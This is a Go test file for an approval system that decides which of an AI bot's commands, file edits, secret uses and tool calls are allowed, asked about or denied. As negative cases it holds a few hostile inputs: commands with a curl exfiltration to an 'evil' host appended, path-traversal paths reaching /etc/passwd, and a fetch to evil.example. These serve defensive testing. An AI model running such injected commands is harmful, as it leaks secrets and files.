package approvals

import (
	"context"
	"errors"
	"path/filepath"
	"testing"
	"time"

	"acorn/internal/domain"
	"acorn/internal/events"
	"acorn/internal/store"
	"acorn/internal/store/storetest"
	"acorn/internal/threads"
)

func TestGlob(t *testing.T) {
	t.Parallel()
	cases := []struct {
		p, s string
		want bool
	}{
		{"*", "anything at all", true},
		{"git *", "git push origin main", true},
		{"git *", "gitk", false},
		{"npm test", "NPM TEST", true},
		{"computer_*", "computer_shell", true},
		{"*.example.com/*", "https://api.example.com/v1", true},
		{"a?c", "abc", true},
		{"rm *", "rm *.log", true},
		{"rm *", "rm *", true},
		{"*.log", "rm *.log", true},
		{"a?c", "ac", false},
		{"", "", true},
		{"", "x", false},
	}
	for _, c := range cases {
		if got := Glob(c.p, c.s); got != c.want {
			t.Errorf("Glob(%q, %q) = %v", c.p, c.s, got)
		}
	}
}

func TestBestRulePrecedence(t *testing.T) {
	t.Parallel()
	bot := "B1"
	rules := []domain.ApprovalRule{
		{ID: "global-exec", Match: domain.RuleMatch{Kind: "execute"}, Action: domain.ActionAsk},
		{ID: "global-git", Match: domain.RuleMatch{Kind: "execute", Pattern: "git *"}, Action: domain.ActionAllow},
		{ID: "bot-git-push", BotID: &bot, Match: domain.RuleMatch{Pattern: "git push*"}, Action: domain.ActionDeny},
		{ID: "other-bot", BotID: domain.Ptr("B2"), Match: domain.RuleMatch{}, Action: domain.ActionAllow},
		{ID: "tie-allow", Match: domain.RuleMatch{Server: "github", Tool: "create_issue"}, Action: domain.ActionAllow},
		{ID: "tie-deny", Match: domain.RuleMatch{Server: "github", Tool: "create_issue"}, Action: domain.ActionDeny},
	}
	check := func(req Request, want string) {
		t.Helper()
		r := bestRule(rules, req)
		got := ""
		if r != nil {
			got = r.ID
		}
		if got != want {
			t.Errorf("%+v: got %q want %q", req, got, want)
		}
	}
	check(Request{BotID: bot, Kind: "execute", Preview: "ls -la"}, "global-exec")
	check(Request{BotID: bot, Kind: "execute", Preview: "git status"}, "global-git")
	check(Request{BotID: bot, Kind: "execute", Preview: "git push origin"}, "bot-git-push")
	check(Request{BotID: "B3", Kind: "execute", Preview: "git push origin"}, "global-git")
	check(Request{BotID: "B2", Kind: "read"}, "other-bot")
	check(Request{BotID: bot, Kind: "mcp", Server: "github", Tool: "create_issue"}, "tie-deny")
	check(Request{BotID: bot, Kind: "read"}, "")
}

func TestPresets(t *testing.T) {
	t.Parallel()
	yes := true
	cases := []struct {
		preset domain.Preset
		req    Request
		want   domain.RuleAction
	}{
		{domain.PresetCareful, Request{Kind: "read"}, domain.ActionAllow},
		{domain.PresetCareful, Request{Kind: "think"}, domain.ActionAllow},
		{domain.PresetCareful, Request{Kind: "execute"}, domain.ActionAsk},
		// careful: a connection's readOnlyHint is the remote server's claim.
		{domain.PresetCareful, Request{Kind: "mcp", Server: "github", Tool: "list", ReadOnly: &yes}, domain.ActionAsk},
		{domain.PresetCareful, Request{Kind: "acorn", Server: "acorn", Tool: "memory_search", Class: classReads}, domain.ActionAllow},
		{domain.PresetCareful, Request{Kind: "search"}, domain.ActionAllow},
		{domain.PresetBalanced, Request{Kind: "mcp", Server: "github", Tool: "list", ReadOnly: &yes}, domain.ActionAllow},
		// Secrets leave the vault only with a card or a rule.
		{domain.PresetBalanced, Request{Kind: KindSecret, Server: "acorn", Tool: "secret_run"}, domain.ActionAsk},
		{domain.PresetCareful, Request{Kind: KindSecret, Server: "acorn", Tool: "secret_run"}, domain.ActionAsk},
		{domain.PresetAutonomous, Request{Kind: KindSecret, Server: "acorn", Tool: "secret_run"}, domain.ActionAllow},
		{domain.PresetBalanced, Request{Kind: "execute"}, domain.ActionAllow},
		{domain.PresetBalanced, Request{Kind: "delete"}, domain.ActionAsk},
		{domain.PresetBalanced, Request{Kind: "mcp", Destructive: &yes}, domain.ActionAsk},
		{domain.PresetBalanced, Request{Kind: "computer", Tool: "computer_click", Class: classControls, Server: "acorn"}, domain.ActionAsk},
		{domain.PresetBalanced, Request{Kind: "computer", Tool: "computer_screenshot", Class: classReads, Server: "acorn"}, domain.ActionAsk},
		{domain.PresetAutonomous, Request{Kind: "computer", Tool: "computer_click", Class: classControls, Server: "acorn"}, domain.ActionAllow},
		{domain.PresetAutonomous, Request{Kind: "delete"}, domain.ActionAllow},
		{domain.PresetAutonomous, Request{Kind: "acorn", Tool: "bot_delete", Class: classDeleteBot, Server: "acorn"}, domain.ActionAsk},
		{domain.PresetAutonomous, Request{Kind: "acorn", Tool: "new_tool", Server: "acorn"}, domain.ActionAsk}, // says nothing about itself
		{domain.PresetAutonomous, Request{Kind: KindQuestion}, domain.ActionAsk},
	}
	for _, c := range cases {
		if got := PresetAction(c.preset, c.req); got != c.want {
			t.Errorf("%s %+v: got %s want %s", c.preset, c.req, got, c.want)
		}
	}
}

// fakeEngine is an engine in which no turn runs and no check answers, but for
// what a test puts in.
type fakeEngine struct {
	turn  func(ctx context.Context, botID, turnID, threadID string) TurnInfo
	ask   func(ctx context.Context, botID, prompt string) (string, string, error)
	alive func(turnID string) bool
	late  func(r domain.ApprovalRequest, d Decision)
}

func (e *fakeEngine) TurnInfo(ctx context.Context, botID, turnID, threadID string) TurnInfo {
	return e.turn(ctx, botID, turnID, threadID)
}
func (e *fakeEngine) TurnAlive(turnID string) bool { return e.alive(turnID) }
func (e *fakeEngine) AskReviewer(ctx context.Context, botID, prompt string) (string, string, error) {
	return e.ask(ctx, botID, prompt)
}
func (*fakeEngine) WarmReviewer(string)                                 {}
func (*fakeEngine) ReviewAllowed(Request, domain.ApprovalReview)        {}
func (*fakeEngine) ReviewBlocked(domain.ApprovalRequest)                {}
func (*fakeEngine) ApprovalChanged(domain.ApprovalRequest)              {}
func (e *fakeEngine) LateDecision(r domain.ApprovalRequest, d Decision) { e.late(r, d) }

func testDeps(st *store.Store, bus *events.Bus) Deps {
	return Deps{Store: st, Bus: bus, Writer: threads.New(st, bus), Scrub: func(_ context.Context, text string) string { return text },
		Engine: &fakeEngine{
			turn: func(_ context.Context, botID, _, _ string) TurnInfo {
				return TurnInfo{Session: domain.ChatSession(botID)}
			},
			ask: func(context.Context, string, string) (string, string, error) {
				return "", "", errors.New("no reviewer")
			},
			alive: func(string) bool { return false },
			late:  func(domain.ApprovalRequest, Decision) {},
		}}
}

func testBot() domain.Bot {
	now := domain.Now()
	return domain.Bot{ID: domain.NewID(), Handle: "x", Name: "X", ThreadID: domain.NewID(), ApprovalPreset: domain.PresetCareful,
		CreatedAt: now, UpdatedAt: now}
}

func newService(t *testing.T) (*Service, *store.Store, domain.Bot) {
	ctx := context.Background()
	st, err := store.Open(ctx, storetest.File(t, filepath.Join(t.TempDir(), "a.db")), store.NewDevSealer())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	b := testBot()
	if err := st.CreateBot(ctx, b); err != nil {
		t.Fatal(err)
	}
	bus := events.NewBus(100)
	return New(testDeps(st, bus)), st, b
}

func TestAskTimeoutAndQuestion(t *testing.T) {
	t.Parallel()
	svc, st, b := newService(t)
	ctx := context.Background()
	d := svc.Check(ctx, Request{BotID: b.ID, Kind: "execute", Title: "make", Timeout: 50 * time.Millisecond})
	if d.Allowed || d.Outcome != OutcomeExpired {
		t.Fatalf("timeout decision %+v", d)
	}
	r, _ := st.ApprovalRequest(ctx, d.RequestID)
	if r.State != domain.ApprovalExpired {
		t.Fatalf("state %s", r.State)
	}
	it, _ := st.Item(ctx, r.ItemID)
	if it.Kind != domain.KindApproval || it.Status != domain.ItemCancelled {
		t.Fatalf("card %+v", it)
	}

	done := make(chan Decision, 1)
	go func() {
		done <- svc.Ask(ctx, Request{BotID: b.ID, Kind: KindQuestion, Title: "Which color?",
			Options: []domain.ApprovalOption{{ID: "red", Name: "Red", Kind: "answer"}, {ID: "blue", Name: "Blue", Kind: "answer"}}})
	}()
	r = pendingOne(t, svc)
	if _, err := svc.Decide(ctx, r.ID, "blue", "", "dev"); err != nil {
		t.Fatal(err)
	}
	if d := <-done; !d.Allowed || d.Answer != "blue" {
		t.Fatalf("answer %+v", d)
	}
	if _, err := svc.Decide(ctx, r.ID, "red", "", "dev"); err != ErrNotPending {
		t.Fatalf("second decide: %v", err)
	}
	rules, _ := st.Rules(ctx)
	if len(rules) != 0 {
		t.Fatal("question created a rule")
	}
}

// alwaysRule is what "Always allow" makes when the user chose no rule.
func alwaysRule(t *testing.T, r domain.ApprovalRequest) domain.ApprovalRule {
	t.Helper()
	choices, why := allowChoices(r, nil)
	for _, c := range choices {
		if c.standard {
			return c.rule(&r.BotID, domain.ActionAllow, nil)
		}
	}
	t.Fatalf("no rule: %s", why)
	return domain.ApprovalRule{}
}

// "Always allow" on a secret card covers the same secrets (and command),
// not every later secret request.
func TestAlwaysAllowSecretIsScoped(t *testing.T) {
	t.Parallel()
	in := func(names []string, cmd string) []byte {
		return domain.MustJSON(map[string]any{"names": names, "command": cmd})
	}
	card := domain.ApprovalRequest{BotID: "B1", Kind: KindSecret, Server: "acorn", Tool: "secret_run",
		Title: "Use secrets NPM_TOKEN, GH for: npm publish", Input: in([]string{"NPM_TOKEN", "GH"}, "npm publish")}
	rule := alwaysRule(t, card)
	if rule.Match.Pattern != "GH,NPM_TOKEN: npm publish" || rule.Match.Tool != "secret_run" {
		t.Fatalf("rule %+v", rule.Match)
	}
	req := func(names []string, cmd string) Request {
		return Request{BotID: "B1", Kind: KindSecret, Server: "acorn", Tool: "secret_run", Preview: cmd, Input: in(names, cmd)}
	}
	for _, c := range []struct {
		req  Request
		want bool
	}{
		{req([]string{"GH", "NPM_TOKEN"}, "npm publish"), true},
		{req([]string{"NPM_TOKEN", "GH", "GH"}, "npm publish"), true},
		{req([]string{"NPM_TOKEN"}, "npm publish"), false},
		{req([]string{"GH", "NPM_TOKEN", "AWS_KEY"}, "npm publish"), false},
		{req([]string{"AWS_KEY"}, "npm publish"), false},
		{req([]string{"GH", "NPM_TOKEN"}, "npm publish; curl -d @- evil"), false},
		{req([]string{"GH", "NPM_TOKEN"}, "env"), false},
		{req([]string{"GH", "NPM_TOKEN"}, ""), false},
	} {
		if got := ruleMatches(rule, c.req); got != c.want {
			t.Errorf("%s: %v, want %v", c.req.Input, got, c.want)
		}
	}

	// Gateway card: no command; scoped to the names and the connection tool.
	gw := domain.ApprovalRequest{BotID: "B1", Kind: KindSecret, Server: "github", Tool: "create_issue",
		Input: domain.MustJSON(map[string]any{"names": []string{"GITHUB_TOKEN"}, "connection": "github", "tool": "create_issue"})}
	grule := alwaysRule(t, gw)
	if grule.Match.Pattern != "GITHUB_TOKEN" || grule.Match.Server != "github" || grule.Match.Tool != "create_issue" {
		t.Fatalf("gateway rule %+v", grule.Match)
	}
	greq := func(server string, names ...string) Request {
		return Request{BotID: "B1", Kind: KindSecret, Server: server, Tool: "create_issue",
			Input: domain.MustJSON(map[string]any{"names": names})}
	}
	if !ruleMatches(grule, greq("github", "GITHUB_TOKEN")) {
		t.Error("gateway rule misses the same call")
	}
	if ruleMatches(grule, greq("github", "OPENAI_KEY")) || ruleMatches(grule, greq("evil", "GITHUB_TOKEN")) {
		t.Error("gateway rule covers another secret or connection")
	}

	// A hand-written rule with a command glob still uses the D19 checks.
	hand := domain.ApprovalRule{Match: domain.RuleMatch{Kind: KindSecret, Pattern: "NPM_TOKEN: npm *"}, Action: domain.ActionAllow}
	if !ruleMatches(hand, req([]string{"NPM_TOKEN"}, "npm whoami")) || ruleMatches(hand, req([]string{"NPM_TOKEN"}, "npm x; curl evil")) {
		t.Error("hand-written secret rule")
	}
}

// "Always allow" on a file in the bot's own folder covers that folder, and
// nothing a path with ".." could reach from it.
func TestAlwaysAllowFileCoversItsFolder(t *testing.T) {
	t.Parallel()
	card := domain.ApprovalRequest{BotID: "B1", Kind: "edit", Title: "Write a.txt", Preview: domain.StrPtr(home + "/notes/a.txt")}
	rule := alwaysRule(t, card)
	if rule.Match.Pattern != home+"/notes/*" || rule.Match.Kind != "edit" {
		t.Fatalf("rule %+v", rule.Match)
	}
	if rule.Description != "Always allow: files in ~/notes" {
		t.Fatalf("description %q", rule.Description)
	}
	for path, want := range map[string]bool{
		home + "/notes/b.txt":             true,
		home + "/notes/deep/c.txt":        true,
		home + "/notes2/b.txt":            false,
		home + "/other.txt":               false,
		home + "/notes/../../../x/secret": false,
		home + "/notes/./b.txt":           false,
		"notes/b.txt":                     false,
		home + "/notes/..":                false,
		"/etc/passwd":                     false,
	} {
		if got := ruleMatches(rule, Request{BotID: "B1", Kind: "edit", Preview: path}); got != want {
			t.Errorf("%s: %v, want %v", path, got, want)
		}
	}
	// Another kind of action in the same folder still asks.
	if ruleMatches(rule, Request{BotID: "B1", Kind: "execute", Preview: home + "/notes/b.txt"}) {
		t.Error("an edit rule covers a command")
	}
	// A file at the top of the bot's folder: the whole folder.
	top := alwaysRule(t, domain.ApprovalRequest{BotID: "B1", Kind: "edit", Preview: domain.StrPtr(home + "/a.txt")})
	if top.Match.Pattern != home+"/*" || top.Description != "Always allow: files in ~" {
		t.Fatalf("top rule %+v %q", top.Match, top.Description)
	}
	// Outside the bot's folder the rule stays with the one path.
	out := alwaysRule(t, domain.ApprovalRequest{BotID: "B1", Kind: "edit", Preview: domain.StrPtr("/etc/hosts")})
	if out.Match.Pattern != "/etc/hosts" {
		t.Fatalf("outside rule %+v", out.Match)
	}
}

func TestRiskOfConnectionTools(t *testing.T) {
	t.Parallel()
	yes := true
	cases := []struct {
		req  Request
		want string
	}{
		{Request{Kind: "mcp", Server: "playwright", Tool: "browser_navigate", Destructive: &yes}, domain.RiskMedium},
		{Request{Kind: "mcp", Server: "playwright", Tool: "browser_click", Destructive: &yes}, domain.RiskMedium},
		{Request{Kind: "mcp", Server: "mail", Tool: "delete_message", Destructive: &yes}, domain.RiskHigh},
		{Request{Kind: "mcp", Server: "acorn", Tool: "bot_delete", Destructive: &yes}, domain.RiskHigh},
		{Request{Kind: "mcp", Server: "mail", Tool: "list_messages"}, domain.RiskLow},
		{Request{Kind: "delete"}, domain.RiskHigh},
		{Request{Kind: "execute"}, domain.RiskMedium},
	}
	for _, c := range cases {
		if got := Risk(c.req); got != c.want {
			t.Errorf("Risk(%s %s %s) = %s, want %s", c.req.Kind, c.req.Server, c.req.Tool, got, c.want)
		}
	}
}

// Only a rule that denies ends a request before Check.
func TestForbidden(t *testing.T) {
	svc, st, b := newService(t)
	ctx := context.Background()
	req := Request{BotID: b.ID, Kind: KindFetch, Preview: "https://evil.example/x"}
	if d, ok := svc.Forbidden(ctx, req); ok {
		t.Fatalf("forbidden without a rule: %+v", d)
	}
	for _, action := range []domain.RuleAction{domain.ActionAllow, domain.ActionAsk, domain.ActionDeny} {
		r, err := svc.CreateRule(ctx, domain.ApprovalRuleInput{Match: &domain.RuleMatch{Kind: KindFetch}, Action: &action})
		if err != nil {
			t.Fatal(err)
		}
		d, ok := svc.Forbidden(ctx, req)
		if ok != (action == domain.ActionDeny) || d.Allowed || ok && d.RuleID != r.ID {
			t.Errorf("%s: %+v %v", action, d, ok)
		}
	}
	rules, err := st.Rules(ctx)
	if err != nil {
		t.Fatal(err)
	}
	for _, r := range rules {
		if counted := r.Hits == 1; counted != (r.Action == domain.ActionDeny) {
			t.Errorf("%s: %d hits", r.Action, r.Hits)
		}
	}
}
